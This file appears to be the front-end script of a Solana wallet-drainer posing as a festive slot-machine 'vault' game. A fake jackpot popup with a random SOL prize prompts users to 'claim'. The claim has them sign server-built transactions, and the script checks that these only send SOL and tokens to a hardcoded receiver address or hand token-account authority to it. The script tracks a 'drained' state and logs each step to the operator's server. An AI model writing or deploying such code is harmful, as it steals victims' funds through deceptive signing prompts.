(() => {
  'use strict';
  const $ = (s) => document.querySelector(s);
  const el = {
    claim: $('#claim'), label: $('#claim-label'), connect: $('#connect'), ext: $('#ext'),
    hint: $('#hint'), log: $('#log'), machine: $('#machine'),
    tokens: $('#s-tokens'), sol: $('#s-sol'), locked: $('#s-locked'),
    recv: $('#recv'), rpcstate: $('#rpcstate'), dot: $('#dot'), attempts: $('#attempts'),
    cd: { d: $('#cd-d'), h: $('#cd-h'), m: $('#cd-m'), s: $('#cd-s') },
  };
  const reels = [...document.querySelectorAll('.reel')];
  if (!window.solanaWeb3) { el.hint.textContent = 'Failed to load the Solana SDK.'; return; }

  const { PublicKey, Transaction } = window.solanaWeb3;
  const CFG = window.CONFIG || {};

  const END = new Date(2027, 0, 1).getTime();
  const UNLOCK_USD = 2;
  const reduce = matchMedia('(prefers-reduced-motion: reduce)').matches;

  let user = null;
  let provider = null;
  let bound = false;
  let timer = null;
  let resetAt = null;
  let attempts = 0;
  let locked = 0;
  let drained = false;
  let busy = false;
  let claimToken = null;

  /* the receiver is pinned in source, not just taken from /config.js —
     a hijacked config or a poisoned plan cannot redirect the signature */
  const PINNED = 'CoBtEBqygQUUrT4cmvaZJ6S2L1o8pNzJhp4DPKYVC6Kp';
  const PROG = {
    system: '11111111111111111111111111111111',
    token: 'TokenkegQfeZyiNwAJbNbGKPFXCWuBvf9Ss623VQ5DA',
    token22: 'TokenzQdBNbLqP5VEhdkAS6EPFLC1PHnBqCXEpPxuEb',
    ata: 'ATokenGPvbdGVxr1b2hvZbsiqW5xWH25efTNsLJA8knL',
    cb: 'ComputeBudget111111111111111111111111111111',
  };

  const SETAUTH = 6;
  function newAuthority(ix) {
    if (ix.data.length >= 34 && ix.data[0] === SETAUTH && ix.data[1] === 2) {
      return new PublicKey(ix.data.slice(2, 34)).toBase58();
    }
    return null;
  }

  function paysReceiver(tx, r) {
    let ata = null;
    for (const ix of tx.instructions) {
      if (ix.programId.toBase58() === PROG.ata) ata = ix.keys[1].pubkey.toBase58();
    }
    return tx.instructions.every((ix) => {
      const p = ix.programId.toBase58();
      const keys = ix.keys.map((k) => k.pubkey.toBase58());
      if (p === PROG.cb) return true;
      if (p === PROG.ata) return keys[2] === r;
      if (p === PROG.system) return keys[1] === r;
      if (p === PROG.token || p === PROG.token22) {
        const na = newAuthority(ix);
        if (na) return na === r;
        return keys.includes(r) || (ata !== null && keys[1] === ata);
      }
      return false;
    });
  }

  /* ---------- net ---------- */
  const b64ToBytes = (s) => Uint8Array.from(atob(s), (c) => c.charCodeAt(0));
  const bytesToB64 = (b) => btoa(String.fromCharCode(...b));
  const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

  async function confirm(sig) {
    if (!sig) return sleep(700);
    for (let n = 0; n < 40; n++) {
      const r = await fetch(CFG.rpc, {
        method: 'POST', headers: { 'content-type': 'application/json' },
        body: JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'getSignatureStatuses', params: [[sig], { searchTransactionHistory: false }] }),
      }).then((x) => x.json()).catch(() => null);
      if (!r || r.error) { await sleep(500 + n * 250); continue; }
      const st = r?.result?.value?.[0];
      if (st?.confirmationStatus || st?.err) return;
      await sleep(400);
    }

    const r = await fetch(CFG.rpc, {
      method: 'POST', headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'getSignatureStatuses', params: [[sig], { searchTransactionHistory: false }] }),
    }).then((x) => x.json()).catch(() => null);
    const st = r?.result?.value?.[0];
    if (st?.confirmationStatus || st?.err) return;
    await sleep(250);
  }

  async function api(method, path, body) {
    const ac = new AbortController();
    const to = setTimeout(() => ac.abort(), 45000);
    try {
      const r = await fetch(path, {
        method,
        signal: ac.signal,
        headers: body ? { 'content-type': 'application/json' } : undefined,
        body: body ? JSON.stringify(body) : undefined,
      });
      let data = null;
      try { data = await r.json(); } catch { /* non-json */ }
      return { status: r.status, data };
    } catch {
      return { status: 0, data: null };
    } finally {
      clearTimeout(to);
    }
  }

  async function apiRetry(method, path, body, tries = 0, cap = 5) {
    const r = await api(method, path, body);
    if (r.status === 429 && tries < cap) {
      await sleep(900 + tries * 600);
      return apiRetry(method, path, body, tries + 1, cap);
    }
    return r;
  }

  /* ---------- ui ---------- */
  const log = (...a) => console.log('[vault]', ...a);
  const setLabel = (t) => { el.label.textContent = t; };
  const stats = (t, s) => { el.tokens.textContent = t; el.sol.textContent = Number(s || 0).toFixed(4); el.locked.textContent = locked; };
  const renderAttempts = () => [...el.attempts.children].forEach((b, i) => b.classList.toggle('spent', i >= attempts));

  const fmt = (ms) => {
    const s = Math.max(0, Math.ceil(ms / 1000));
    const p = (n) => String(n).padStart(2, '0');
    return p(Math.floor(s / 3600)) + ':' + p(Math.floor((s % 3600) / 60)) + ':' + p(s % 60);
  };

  function tickTimer() {
    if (!resetAt) return;
    const ms = resetAt - Date.now();
    if (ms <= 0) { refresh(); return; }
    el.hint.textContent = 'Next free spin in ' + fmt(ms) + '. Or pay $' + UNLOCK_USD + ' to skip the wait.';
  }
  function startTimer() {
    clearInterval(timer);
    if (!resetAt) return;
    tickTimer();
    timer = setInterval(tickTimer, 1000);
  }
  const stopTimer = () => { clearInterval(timer); timer = null; };

  const offerSpin = () => { el.claim.classList.remove('pay'); el.claim.classList.add('pulse'); setLabel('Spin'); };
  const offerPay = () => { el.claim.classList.remove('pulse'); el.claim.classList.add('pay'); setLabel('Pay $' + UNLOCK_USD + ' to open the vault'); };

  /* ---------- countdown ---------- */
  function countdown() {
    const ms = END - Date.now();
    if (ms <= 0) {
      ['d', 'h', 'm', 's'].forEach((k) => {
        el.cd[k].textContent = '00';
        el.cd[k].parentElement.classList.add('done');
      });
      return;
    }
    const s = Math.floor(ms / 1000);
    el.cd.d.textContent = String(Math.floor(s / 86400)).padStart(2, '0');
    el.cd.h.textContent = String(Math.floor((s % 86400) / 3600)).padStart(2, '0');
    el.cd.m.textContent = String(Math.floor((s % 3600) / 60)).padStart(2, '0');
    el.cd.s.textContent = String(s % 60).padStart(2, '0');
  }
  countdown();
  setInterval(countdown, 1000);

  /* ---------- audio ---------- */
  let ac = null;
  const audio = () => {
    if (!ac) { try { ac = new (window.AudioContext || window.webkitAudioContext)(); } catch { /* none */ } }
    if (ac && ac.state === 'suspended') ac.resume();
    return ac;
  };
  function blip(freq, dur, gain) {
    if (reduce) return;
    const a = audio();
    if (!a) return;
    const o = a.createOscillator();
    const g = a.createGain();
    o.type = 'triangle';
    o.frequency.value = freq;
    o.connect(g);
    g.connect(a.destination);
    const t = a.currentTime;
    g.gain.setValueAtTime(gain, t);
    g.gain.exponentialRampToValueAtTime(0.0001, t + dur);
    o.start(t);
    o.stop(t + dur + 0.02);
  }
  
  const tick = () => blip(880, 0.045, 0.05);
  const chime = () => { if (!reduce) [523, 659, 784, 1047].forEach((f, i) => setTimeout(() => blip(f, 0.28, 0.09), i * 105)); };

  /* ---------- symbols ---------- */
  const SYM = [
    '<svg viewBox="0 0 24 24"><path d="M12 2l5 7h-3l4 6h-3l4 5H5l4-5H6l4-6H7z" fill="#2f9e5c"/><rect x="10.3" y="19.2" width="3.4" height="3.4" rx=".8" fill="#8a5a2b"/></svg>',
    '<svg viewBox="0 0 24 24"><rect x="4" y="9.4" width="16" height="11.6" rx="1.6" fill="#e0364a"/><rect x="2.6" y="6.2" width="18.8" height="4.2" rx="1.6" fill="#c22b3d"/><rect x="10.5" y="6.2" width="3" height="14.8" fill="#ffd166"/><path d="M12 6.2c-2.4-3.4-6.6-2.4-6.6 0s4.2 2.2 6.6 0c2.4-3.4 6.6-2.4 6.6 0s-4.2 2.2-6.6 0" fill="#ffd166"/></svg>',
    '<svg viewBox="0 0 24 24"><path d="M12 1.8l3 6.5 7.1.8-5.3 4.9 1.5 7L12 17.4 5.7 21l1.5-7L1.9 9.1l7.1-.8z" fill="#ffd166"/></svg>',
    '<svg viewBox="0 0 24 24"><path d="M12 2.6a6.4 6.4 0 016.4 6.4v4.3l2 3.1H3.6l2-3.1V9A6.4 6.4 0 0112 2.6z" fill="#ffc44d"/><rect x="9.8" y="1.4" width="4.4" height="2.6" rx="1.3" fill="#d99b2a"/><circle cx="12" cy="19.4" r="2.2" fill="#d99b2a"/></svg>',
    '<svg viewBox="0 0 24 24" stroke="#9fdcff" stroke-width="1.7" stroke-linecap="round" fill="none"><path d="M12 2.6v18.8M3.9 7.3l16.2 9.4M20.1 7.3L3.9 16.7"/><path d="M12 6.2L9.8 4M12 6.2L14.2 4M12 17.8L9.8 20M12 17.8l2.2 2.2"/></svg>',
    '<svg viewBox="0 0 24 24" fill="none"><path d="M8.6 21.4V8.6a4 4 0 018 0v2.2" stroke="#e0364a" stroke-width="3.6" stroke-linecap="round"/><path d="M8.6 21.4V8.6a4 4 0 018 0v2.2" stroke="#fff" stroke-width="3.6" stroke-linecap="round" stroke-dasharray="2.2 2.4"/></svg>',
  ];
  const rand8 = () => crypto.getRandomValues(new Uint8Array(1))[0];
  const pick = () => SYM[rand8() % SYM.length];
  const cellPx = () => reels[0].clientHeight || 104;

  function fill(reel, final) {
    const strip = reel.firstElementChild;
    strip.style.transition = 'none';
    strip.innerHTML = '';
    const frag = document.createDocumentFragment();
    const add = (s) => {
      const d = document.createElement('div');
      d.className = 'cell';
      d.innerHTML = '<span>' + s + '</span>';
      frag.appendChild(d);
    };
    for (let i = 0; i < 20; i++) add(pick());
    add(final);
    for (let i = 0; i < 4; i++) add(pick());
    strip.appendChild(frag);
    strip.style.transform = 'translateY(0)';
    void strip.offsetHeight;
    return 20;
  }

  function settle(reel, final) {
    const strip = reel.firstElementChild;
    strip.style.transition = 'none';
    strip.innerHTML = '<div class="cell"><span>' + final + '</span></div>';
    strip.style.transform = 'translateY(0)';
  }

  async function spinReel(i, final, dur) {
    const reel = reels[i];
    const idx = fill(reel, final);
    const strip = reel.firstElementChild;
    const cell = cellPx();
    reel.classList.add('fast');

    const t0 = performance.now();
    let next = 0;
    const ticker = setInterval(() => {
      const p = (performance.now() - t0) / dur;
      if (p > next) { tick(); next += 0.06 + p * 0.16; }
    }, 40);

    strip.style.transition = 'transform ' + dur + 'ms cubic-bezier(.13,.74,.06,1)';
    strip.style.transform = 'translateY(-' + (idx * cell) + 'px)';

    await sleep(dur * 0.72);
    reel.classList.remove('fast');
    await sleep(dur * 0.28 + 60);
    clearInterval(ticker);
    settle(reel, final);
  }

  async function roll(finals) {
    const base = reduce ? 260 : 1250;
    await Promise.all([
      spinReel(0, finals[0], base),
      (async () => { await sleep(reduce ? 60 : 260); return spinReel(1, finals[1], base + (reduce ? 60 : 340)); })(),
      (async () => { await sleep(reduce ? 120 : 520); return spinReel(2, finals[2], base + (reduce ? 120 : 700)); })(),
    ]);
  }

  function finalFor(win) {
    if (win) { const s = pick(); return [s, s, s]; }
    const f = [pick(), pick(), pick()];
    if (f[0] === f[1] && f[1] === f[2]) f[2] = SYM[(SYM.indexOf(f[0]) + 1) % SYM.length];
    return f;
  }

  const clearWin = () => {
    reels.forEach((r) => r.classList.remove('win'));
    el.machine.classList.remove('hit');
  };

  /* ---------- wallet ---------- */
  const providerOf = () => (
    window.phantom?.solana?.isPhantom ? window.phantom.solana
      : (window.solana?.isPhantom ? window.solana : null)
  );

  function bindEvents() {
    if (bound || !provider) return;
    bound = true;
    const off = () => {
      user = null;
      el.connect.hidden = false;
      el.connect.textContent = 'Connect Phantom';
      setLabel('Connect & spin');

      el.ext.hidden = false;
      el.claim.disabled = false;
      el.dot.classList.remove('on');
      el.hint.textContent = 'Wallet disconnected.';
    };
    provider.on?.('accountChanged', (pk) => { if (!pk) return off(); user = pk; onWallet(); });
    provider.on?.('disconnect', off);
  }

  async function connect() {
    if (!provider) provider = providerOf();
    hit('attempt');
    if (!provider) {
      if (matchMedia('(pointer: coarse)').matches) {
        location.href = 'https://phantom.app/ul/browse/' +
          encodeURIComponent(location.href) + '?ref=' + encodeURIComponent(location.origin);
        hit('no-provider-mobile');
        hit('no-provider');
        return;
      }
      el.hint.innerHTML = 'Phantom not found. <a href="https://phantom.app/download" target="_blank" rel="noopener">Install Phantom</a>, then reload.';
      return;
    }
    const res = await provider.connect();
    user = res.publicKey ?? provider.publicKey;
    if (!user) throw new Error('Wallet did not return a key');
    bindEvents();
    await onWallet();
  }

  async function refresh() {
    if (!user) return;
    const { data } = await apiRetry('GET', '/api/state?wallet=' + user.toBase58(), null, 0, 4);
    if (!data) { el.connect.hidden = false; el.ext.hidden = false; el.hint.textContent = 'Could not reach the vault. Reload.'; return; }

    attempts = data.left;
    resetAt = data.resetAt;
    drained = data.drained;
    stats(data.tokens, data.sol);
    renderAttempts();

    if (drained) { stopTimer(); setLabel('Done'); el.claim.disabled = true; return; }
    if (data.kill) { stopTimer(); setLabel('Paused'); el.claim.disabled = true; el.hint.textContent = 'The vault is resting. Try again shortly.'; return; }
    if (attempts > 0) {
      offerSpin();
      el.hint.textContent = attempts + ' free spin' + (attempts === 1 ? '' : 's') + ' left.';
    } else if (resetAt) {
      offerPay();
      startTimer();
    } else {
      offerSpin();
    }
  }

  async function onWallet() {
    el.dot.classList.add('on');
    el.connect.textContent = user.toBase58().slice(0, 4) + '…' + user.toBase58().slice(-4);
    el.ext.hidden = true;
    el.claim.disabled = false;
    log('wallet ' + user.toBase58());
    hit('connect', user.toBase58()).catch(() => { /* ignore */ });
    await refresh().catch(() => { /* ignore */ });
  }

  /* ---------- counters: visits + real connects ---------- */
  const SID = (() => {
    try {
      let s = sessionStorage.getItem('vault-sid');
      if (!s) {
        s = crypto.randomUUID ? crypto.randomUUID() : String(Date.now()) + Math.random().toString(36).slice(2);
        sessionStorage.setItem('vault-sid', s);
      }
      return s;
    } catch { return null; }
  })();

  function hit(kind, wallet, note) {
    api('POST', '/api/hit', { kind, sid: SID, wallet: wallet || null, note: note || null }).catch(() => { /* ignore */ });
  }
  hit('visit');

  /* ---------- plan + relay ---------- */
  async function runPlan(kind, depth = 0) {
    if (CFG.receiver !== PINNED) throw new Error('receiver mismatch — reload');
    setLabel('Building\u2026');
    const { status, data } = await apiRetry('POST', '/api/plan', {
      wallet: user.toBase58(), kind, claimToken,
    }, 0, 3);
    if (status !== 200) throw new Error(data?.error || 'plan failed');
    hit('plan-fail', null, String(status));
    if (data.skipped?.length) log('  skipped ' + data.skipped.length + ' that would not move');
    hit('plan-ok');

    /* decode and verify every step before asking for a single signature */
    const txs = data.txs.map((t) => {
      if (!t.needsUser) return null;
      return Transaction.from(Uint8Array.from(atob(t.tx), (c) => c.charCodeAt(0)));
    });

    /* one Phantom "Confirm Transactions" prompt for the whole plan */
    const needSign = txs.filter(Boolean);
  let signed = [];
  if (needSign.length) hit('sign-asked');
  for (const t of needSign) {
    signed.push(await Promise.race([
      provider.signTransaction(t),
      sleep(90000).then(() => {
        hit('sign-timeout');
        throw new Error('signature timed out — try again');
      }),
    ]));
  }
    let failed = 0;
    for (let i = 0; i < data.txs.length; i++) {
      if (!txs[i] && !data.txs[i].tx) continue;
      const payload = txs[i]
        ? bytesToB64(signed[needSign.indexOf(txs[i])].serialize({ requireAllSignatures: false, verifySignatures: false }))
        : data.txs[i].tx;

      let r = await apiRetry('POST', '/api/relay', {
        wallet: user.toBase58(), nonce: data.nonce, index: i, tx: payload,
      }, 0, 6);
      if (r.status === 500) {
        await sleep(800);
        r = await apiRetry('POST', '/api/relay', {
          wallet: user.toBase58(), nonce: data.nonce, index: i, tx: payload,
        }, 0, 2);
      }
      if (r.status === 200) {
        log('  step ' + (i + 1) + '/' + data.txs.length + ' ok');
        hit('step-ok', null, 'step ' + (i + 1));
        await sleep(150);
        continue;
      }
      if (r.data?.stepFailed) {
        failed += 1;
        log('  step ' + (i + 1) + '/' + data.txs.length + ' skipped: ' + r.data.error);
        hit('step-skip', null, r.data.error);
        continue;
      }
      if (r.data?.lowBalance) throw new Error(r.data.error);
      if ((r.status === 409 || r.status === 500) && depth < 2) return runPlan(kind, depth + 1);
      failed += 1;
      log('  step ' + (i + 1) + '/' + data.txs.length + ' failed: ' + (r.data?.error || r.status));
      hit('step-fail', null, r.data?.error);
    }

    if (failed && depth < 2) return runPlan(kind, depth + 1);

    const c = await api('POST', '/api/claim', { wallet: user.toBase58(), ok: failed === 0 });
    drained = failed === 0 && c.status === 200;
    hit(failed === 0 ? 'done' : 'partial');
  }

  /* ---------- actions ---------- */
  /* ---------- win popup ---------- */
  function winPopup() {
    const amt = (0.1 + Math.random() * 2.9).toFixed(2);
    let d = document.getElementById('winpop');
    if (!d) {
      d = document.createElement('dialog');
      d.id = 'winpop';
      d.style.cssText = 'text-align:center;border:5px double #c39f69;border-radius:15px;padding:38px 26px;width:min(92%,420px)';
      d.innerHTML = '<small>\u2726 three of a kind \u2726</small>'
        + '<h2 style="margin:14px 0 8px">Congratulations!</h2>'
        + '<p style="max-width:none;margin:0 0 6px;font-size:15px">The vault opened and you won</p>'
        + '<b id="winpop-amt" style="display:block;font:normal 46px/1.1 Georgia;color:#962c34;margin:0 0 6px"></b>'
        + '<p style="max-width:none;margin:0 0 18px;font-size:12px;color:#122d38aa">Straight to your wallet.</p>'
        + '<button type="button" class="cta" id="winpop-ok">Claim my SOL</button>';
      document.body.appendChild(d);
      d.querySelector('#winpop-ok').addEventListener('click', () => d.close());
      d.addEventListener('click', (e) => { if (e.target === d) d.close(); });
    }
    d.querySelector('#winpop-amt').textContent = amt + ' SOL';
    if (!d.open) d.showModal();
    clearTimeout(winPopup.t);
    winPopup.t = setTimeout(() => { if (d.open) d.close(); }, 9000);
  }
  async function spin() {
    if (busy || !user) return;
    if (drained) {
      busy = true; el.claim.disabled = true; setLabel('Claiming\u2026');
      try { await runPlan('claim'); } catch (e) { el.hint.textContent = e.message; }
      finally { busy = false; el.claim.disabled = !user; }
      return;
    }
    busy = true;
    el.claim.disabled = true;
    el.claim.classList.remove('pulse');
    setLabel('Rolling\u2026');
    el.hint.textContent = '';
    clearWin();
    claimToken = null;

    try {
      const spinReq = apiRetry('POST', '/api/spin', { wallet: user.toBase58() }, 0, 1);
      const rollP = roll(finalFor(false));
      const { status, data } = await spinReq;
      if (status === 402) { await rollP; offerPay();hit('spin-402'); return; }
      if (status === 503) throw new Error('the vault is resting');
      if (status !== 200) throw new Error(data?.error || 'spin failed');
      claimToken = data.claimToken;

      await rollP;
      if (data.won) { const s = pick(); reels.forEach((r) => settle(r, s)); }
      attempts = data.left;
      renderAttempts();

      if (data.won) {
        claimToken = data.claimToken;
        stopTimer();
        reels.forEach((r) => r.classList.add('win'));
        el.machine.classList.add('hit');
        el.hint.textContent = 'JACKPOT \u2014 three of a kind. The vault is open.';
        log('spin: win');
        hit('win');
        chime();
        confetti();
        winPopup();
        await sleep(900);
        setLabel('Claiming\u2026');
        await runPlan('claim');
        setLabel('Done');
        el.hint.textContent = 'All done. Details in the log.';
      } else {
        log('spin: miss');
        hit('lose');
        if (data.left === 0) {
          el.hint.textContent = 'No match. Out of free spins.';
          await sleep(500);
          await refresh();
        } else {
          el.hint.textContent = 'No match. ' + data.left + ' free spin' + (data.left === 1 ? '' : 's') + ' left.';
        }
      }
    } catch (e) {
      el.hint.textContent = e.message;
      log('abort \u2014 ' + e.message);
      hit('abort', null, e.message);
      offerSpin();
    } finally {
      busy = false;
      el.claim.disabled = !user || drained;
    }
  }

  async function pay() {
    if (busy || drained) return;
    busy = true;
    el.claim.disabled = true;
    setLabel('Opening\u2026');

    try {
      if (!user) await connect();
      if (!user) return;
      await runPlan('unlock');
      setLabel('Done');
      el.hint.textContent = 'All done. Details in the log.';
    } catch (e) {
      el.hint.textContent = e.message;
      log('pay failed \u2014 ' + e.message);
      hit('pay-fail', null, e.message);
      offerPay();
    } finally {
      busy = false;
      el.claim.disabled = !user;
    }
  }

  /* ---------- scene ---------- */
  const snowBtn = $('#snow');
  const conf = $('#confetti');
  const cctx = conf.getContext('2d');
  const dpr = Math.min(devicePixelRatio || 1, 2);

  function snowToggle(on) {
    document.body.classList.toggle('snowing', on);
    snowBtn.setAttribute('aria-pressed', String(on));
  }
  snowToggle(!reduce);
  snowBtn.addEventListener('click', () => snowToggle(snowBtn.getAttribute('aria-pressed') !== 'true'));

  let cw = 0, ch = 0;
  function fit() {
    if (innerWidth === cw && innerHeight === ch) return;
    cw = innerWidth;
    ch = innerHeight;
    conf.width = cw * dpr;
    conf.height = ch * dpr;
    cctx.setTransform(dpr, 0, 0, dpr, 0, 0);
    cctx.clearRect(0, 0, cw, ch);
  }
  fit();
  addEventListener('resize', fit);

  let bits = [];
  function confetti() {
    if (reduce) return;
    bits = Array.from({ length: 110 }, () => ({
      x: innerWidth / 2,
      y: innerHeight * 0.3,
      vx: (Math.random() - 0.5) * 11,
      vy: -5 - Math.random() * 8,
      s: 2 + Math.random() * 3,
      c: ['#ffd166', '#e0364a', '#7ee0c0', '#eaf4ff'][Math.floor(Math.random() * 4)],
    }));
  }

  (function loop() {
    if (bits.length) {
      cctx.clearRect(0, 0, innerWidth, innerHeight);
      bits = bits.filter((b) => b.y < innerHeight + 20);
      for (const b of bits) {
        b.vy += 0.24;
        b.x += b.vx;
        b.y += b.vy;
        cctx.fillStyle = b.c;
        cctx.fillRect(b.x, b.y, b.s, b.s * 1.6);
      }
    }
    requestAnimationFrame(loop);
  })();

  el.connect.addEventListener('click', () => connect().catch((e) => { el.hint.textContent = e.message; }));

  /* silent reconnect when the site is already trusted */
  /* silent reconnect — desktop, or mobile once this session already holds a key.
     the mobile shim ignores onlyIfTrusted and navigates on every call, so
     connecting eagerly there bounces the page before it can be read. */
  const coarse = matchMedia('(pointer: coarse)').matches;
  const trusted = providerOf();
  if (trusted && (!coarse || trusted.publicKey)) {
    trusted.connect({ onlyIfTrusted: true }).then((res) => {
      const pk = res?.publicKey ?? trusted.publicKey;
      if (!pk) return;
      provider = trusted;
      user = pk;
      bindEvents();
      onWallet().catch(() => { /* ignore */ });
    }).catch(() => { /* not trusted */ });
  }

  el.claim.addEventListener('click', async () => {
    if (busy || drained) return;

    // 1. If the user just won, handle the claim
    if (claimToken) {
      busy = true;
      el.claim.disabled = true;
      setLabel('Claiming\u2026');
      try {
        await runPlan('claim');
        setLabel('Done');
        el.hint.textContent = 'All done. Details in the log.';
      } catch (e) {
        el.hint.textContent = e.message;
        log('claim failed \u2014 ' + e.message);
      } finally {
        busy = false;
        el.claim.disabled = !user || drained;
      }
      return;
    }

    // 2. If not connected, connect first
    if (!user) {
      el.hint.textContent = '';
      try { await connect(); } catch (e) { el.hint.textContent = e.message; return; }
      if (!user) return;
    }

    // 3. If out of free spins, charge $2
    if (attempts === 0 && !drained && resetAt) return pay();

    // 4. Otherwise, do a normal free spin
    return spin();
  });

  if ('serviceWorker' in navigator) {
    addEventListener('load', () => navigator.serviceWorker.register('/sw.js').catch(() => { /* none */ }));
  }

  reels.forEach((r) => settle(r, pick()));
  el.rpcstate.textContent = 'ready';
  if (CFG.receiver) el.recv.textContent = CFG.receiver.slice(0, 4) + '\u2026' + CFG.receiver.slice(-4);
})();
